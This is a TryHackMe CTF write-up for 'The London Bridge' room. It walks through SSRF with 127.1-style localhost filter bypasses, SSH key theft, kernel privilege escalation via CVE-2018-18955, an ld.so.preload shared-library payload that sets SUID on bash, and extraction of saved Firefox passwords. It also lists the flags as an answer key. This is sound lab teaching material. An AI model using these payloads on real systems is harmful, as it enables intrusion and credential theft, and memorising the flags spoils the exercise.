---
tags:
  - CTF
  - TryHackMe
  - writeup
  - 113-Ubuntu
  - credential-extraction
  - cve-2018-18955
  - firefox
  - include
  - kernel-exploit
  - privesc
  - ssrf
  - web
  - firefox-credential-extraction
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{l0n6_l1v3_7h3_qu33n}
  user: THM{l0n6_l1v3_7h3_qu33n}
  root: THM{l0nd0n_br1d63_p47ch3d}
---

# The London Bridge — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **Category:** Web / SSRF / Kernel Exploit / Firefox Credential Extraction
- **Link:** https://tryhackme.com/r/room/thelondonbridge

---

## Summary

A Python/Gunicorn web app on port 8080 with an image gallery. The gallery page hints at URL-based uploads, but the real entry point is a hidden `/view_image` endpoint discovered via directory fuzzing. Parameter fuzzing on that endpoint reveals a `www` parameter vulnerable to SSRF. The server filters `127.0.0.1` and `localhost`, but `127.1` bypasses it. Through the SSRF, an internal web server on port 80 is discovered with directory listing enabled on `.ssh`, leaking beth's private key. After SSH as beth, the box runs kernel 4.15.0-112 (Ubuntu 18.04), which is vulnerable to CVE-2018-18955 for root. The final objective is extracting charles's saved Firefox browser password using `firefox_decrypt`.

---

## Flags

| Question | Answer |
|----------|--------|
| User Flag | `THM{l0n6_l1v3_7h3_qu33n}` |
| Root Flag | `THM{l0nd0n_br1d63_p47ch3d}` |
| Password of Charles | `thekingofengland` |

---

## Enumeration

### Port Scan

```
22/tcp    open  ssh         OpenSSH 7.6p1 Ubuntu 4ubuntu0.7
8080/tcp  open  http-proxy  gunicorn
```

### Web App Surface

```
/gallery    — image upload (image-only filter, Python app so no PHP tricks)
/contact    — contact form (tested XSS/SSTI, countermeasures in place)
/view_image — hidden endpoint, 405 on GET, accepts POST
/uploads    — uploaded image storage
```

Key observations:
- Source code on `/gallery` contains a comment about uploading images via URL
- The app is Python/Gunicorn, so file upload bypass via PHP shells is not viable
- Contact form does not trigger outbound connections (no blind XSS)

### Directory Fuzzing

```bash
ffuf -u 'http://<TARGET_IP>:8080/FUZZ' -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt -mc all -ic -t 50 -fs 232
```

Discovered `/view_image` -- returns 405 Method Not Allowed on GET, but accepts POST and renders a URL input form.

### Parameter Fuzzing

The form uses an `image_url` parameter, but it just reflects the input into an `<img>` tag without making a server-side request. Fuzzing for additional POST parameters:

```bash
ffuf -u 'http://<TARGET_IP>:8080/view_image' \
  -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -X POST -d 'FUZZ=http://<ATTACKER_IP>/test' -mc all -t 50 -ic -fs 823
```

Discovered: `www` -- this parameter triggers a server-side fetch and returns the response content. This is the SSRF vector.

> [!important] The Decoy Parameter
> `image_url` only reflects into an `<img>` tag client-side. The real SSRF parameter `www` is hidden and only found via POST parameter fuzzing. Two parameters on the same endpoint with completely different behavior.

---

## Exploitation

### SSRF with Localhost Filter Bypass

Using `127.0.0.1` or `localhost` in the `www` parameter returns `403 FORBIDDEN`. Bypass using shorthand IP notation:

```
www=http://127.1/
```

This reveals an internal web application running on port 80 (not externally accessible).

> [!note] Localhost Bypass
> HackTricks documents many bypass variants for localhost filters. `127.1` works because most URL parsers and the kernel resolve it identically to `127.0.0.1`, but string-matching filters don't catch it.

### Internal Service Enumeration via SSRF

Fuzz directories on the internal web server through the SSRF:

```bash
ffuf -u 'http://<TARGET_IP>:8080/view_image' \
  -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -X POST -d 'www=http://127.1/FUZZ' -mc all -t 50 -ic -fs 469
```

Discovered: `.ssh` -- directory listing enabled, containing `id_rsa` and `authorized_keys`.

### SSH Key Extraction

```bash
# Grab the private key
curl -s 'http://<TARGET_IP>:8080/view_image' -d 'www=http://127.1/.ssh/id_rsa' -o id_rsa
chmod 600 id_rsa

# Identify the username from authorized_keys
curl -s 'http://<TARGET_IP>:8080/view_image' -d 'www=http://127.1/.ssh/authorized_keys'
# → ssh-rsa AAAA... beth@london
```

### Initial Foothold -- SSH as beth

```bash
ssh -i id_rsa beth@<TARGET_IP>
```

User flag location: `/home/beth/__pycache__/user.txt`

---

## Privilege Escalation -- CVE-2018-18955

### Kernel Fingerprinting

```bash
uname -a
# Linux london 4.15.0-112-generic #113-Ubuntu SMP Thu Jul 9 23:41:39 UTC 2020
```

Ubuntu 18.04 with kernel 4.15.0-112 -- LinPEAS flags CVE-2018-18955 as probable.

### CVE-2018-18955 -- subuid_shell

This exploits a bug in how the Linux kernel maps subordinate user/group IDs in user namespaces, allowing an unprivileged user to gain root.

**Required files** from [bcoles/kernel-exploits](https://github.com/bcoles/kernel-exploits/tree/master/CVE-2018-18955):
- `exploit.dbus.sh`
- `rootshell.c`
- `subshell.c`
- `subuid_shell.c`

Transfer to target and execute:

```bash
beth@london:/tmp/exp$ bash exploit.dbus.sh
[*] Compiling...
[*] Creating /usr/share/dbus-1/system-services/org.subuid.Service.service...
[*] Creating /etc/dbus-1/system.d/org.subuid.Service.conf...
[*] Launching dbus service...
[+] Success: -rwsrwxr-x 1 root root 8392 Sep 26 10:11 /tmp/sh
[*] Cleaning up...
[*] Launching root shell: /tmp/sh

root@london:/tmp/exp# id
uid=0(root) gid=0(root) groups=0(root),1000(beth)
```

Root flag location: `/root/.root.txt`

---

## Post-Exploitation -- Charles's Firefox Password

### Firefox Profile Discovery

```bash
root@london:# ls -la /home/charles/
drw------- 3 charles charles 4096 Apr 23 22:11 .
drwxr-xr-x 4 root    root    4096 Mar 10  2024 ..
drw------- 3 charles charles 4096 Mar 16  2024 .mozilla

root@london:# ls /home/charles/.mozilla/firefox/
8k3bf3zp.charles
```

### Exfiltration and Decryption

```bash
# On target (as root)
tar -cvzf /tmp/firefox.tar.gz -C /home/charles/.mozilla firefox

# On attacker
scp -i id_rsa beth@<TARGET_IP>:/tmp/firefox.tar.gz .
tar -xvzf firefox.tar.gz
chmod -R 777 firefox
```

Decrypt saved credentials using [firefox_decrypt](https://github.com/unode/firefox_decrypt):

```bash
python3 firefox_decrypt.py firefox/8k3bf3zp.charles/
# Website:   https://www.buckinghampalace.com
# Username:  Charles
# Password:  thekingofengland
```

> [!tip] Firefox Credential Extraction
> This technique shows up in OSCP-adjacent certs. The key files are `key4.db` and `logins.json`, but `firefox_decrypt` works best with the full profile directory. Always check for `.mozilla` in user home dirs during post-exploitation.

---

## Alternative Root Path -- Symlink Abuse (Unintended)

The gunicorn app on port 8080 runs as **root** (`ps -aux | grep gunicorn` confirms). The app reads from and writes to `/home/beth/uploads`, which beth owns.

### Arbitrary File Read

```bash
# Replace uploads dir with symlink
mv ~/uploads ~/uploads.bak
ln -s /etc ~/uploads
```

Now `/gallery` lists the contents of `/etc`, and `/uploads/<filename>` serves any file from the symlinked directory. Point the symlink at `/root` to read the root flag, or at `/home/charles/.mozilla/firefox/8k3bf3zp.charles` to download credential files.

### Arbitrary File Write → Root Shell

The `/upload` endpoint writes files to `app.config['UPLOAD_FOLDER']` (now symlinked). There's a PIL `verify()` check, but it validates file integrity, not image format. Bypass by prepending a valid PPM image header to the payload.

**Attack chain:**
1. Symlink `~/uploads` → `/etc`
2. Upload a file named `ld.so.preload` containing: PPM header + newline + `/tmp/pe.so`
3. Compile a malicious shared library that sets SUID on `/bin/bash`:

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/chmod +s /bin/bash");
}
```

```bash
gcc -fPIC -shared -o /tmp/pe.so /tmp/pe.c -nostartfiles
```

4. Run any SUID binary (e.g. `ping`) to trigger the preload
5. `/bin/bash -p` for root shell

> [!warning] Unintended Path
> This works because the gunicorn process runs as root and follows symlinks in beth's home directory. The intended path is the kernel exploit, but this is a cleaner chain that doesn't depend on kernel version.

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| PHP upload via `/gallery` | Python/Gunicorn app, PHP not interpreted |
| XSS via contact form | Working countermeasures, no outbound callback |
| SSTI on contact form | Input sanitized |
| SSRF with `127.0.0.1` / `localhost` | String-matching filter returns 403 |
| `image_url` parameter on `/view_image` | Client-side only, reflects into `<img>` tag without server fetch |

---

## Bad Habits This Room Catches

> [!danger] **Fuzz POST Parameters — Not Just Directories**
> The SSRF vector is the hidden `www` POST parameter on `/view_image`. The obvious `image_url` parameter is a client-side decoy. Most beginners fuzz directories and file paths but never fuzz parameter names. Tools like `ffuf` with `-X POST -d 'FUZZ=<value>'` against a parameter wordlist find hidden attack surfaces that directory brute-forcing will never reveal.

> [!danger] **Check `.mozilla` and Browser Profile Directories During Post-Exploitation**
> Charles's saved Firefox password (`thekingofengland`) is in `/home/charles/.mozilla/firefox/`. If you stop at "root flag found," you miss this. Browser credential extraction with `firefox_decrypt` is a standard post-exploitation task that shows up in OSCP-adjacent certs. Always check for `.mozilla`, `.config/google-chrome`, and `.config/chromium`.

---

## Don't Walk Into This

> [!warning] **Using `127.0.0.1` or `localhost` in SSRF Without Testing Bypass Variants**
> The SSRF filter blocks `127.0.0.1` and `localhost` — both return 403. The instinct is "SSRF is blocked." But `127.1` bypasses it cleanly. String-matching filters almost never catch all localhost representations. Before giving up on an SSRF, try: `127.1`, `0x7f000001`, `127.0.0.1.nip.io`, `0177.0.0.1`, `2130706433`. HackTricks has the full list.

> [!warning] **Uploading a PHP Shell to a Python/Gunicorn Application**
> The gallery has a file upload feature. The instinct is "upload = webshell." But this is a Python app — PHP won't be interpreted. The upload form is a dead end for code execution. Always check the web server technology (response headers, nmap output) before choosing a payload format.

---

## Key Lessons

> [!tip] Always Fuzz POST Parameters
> The `image_url` parameter was a decoy. The real SSRF vector (`www`) was only discoverable through parameter fuzzing on the same endpoint. Don't stop at the first parameter you find.

> [!tip] Localhost Filter Bypass
> `127.1`, `0x7f000001`, `017700000001`, `127.0.0.1.nip.io` and many other variants can bypass naive string filters. HackTricks SSRF page is the reference.

> [!tip] Kernel Version Matters
> Ubuntu 18.04 with 4.15.0 kernels has multiple known privesc paths. Always run `uname -a` and cross-reference with LinPEAS or searchsploit before going manual.

> [!tip] Check for Browser Profiles
> `.mozilla`, `.config/google-chrome`, and similar directories in user homes can contain saved credentials. `firefox_decrypt` handles Firefox profiles; for Chrome, the encryption is OS-dependent.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Known CVE exploitation** — CVE-2018-18955 demonstrates the importance of patching known vulnerabilities promptly.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**SSH key hygiene** — private keys with weak permissions or left in accessible locations enable lateral movement.

## Tools Used

- `nmap`, `ffuf`, `curl`
- LinPEAS
- CVE-2018-18955 exploit (bcoles/kernel-exploits)
- firefox_decrypt (unode/firefox_decrypt)

---

## Tags

#ctf #thm #tryhackme #ssrf #kernel-exploit #firefox #cve-2018-18955 #web #privesc #credential-extraction

---

*TryHackMe — The London Bridge | Pwned*
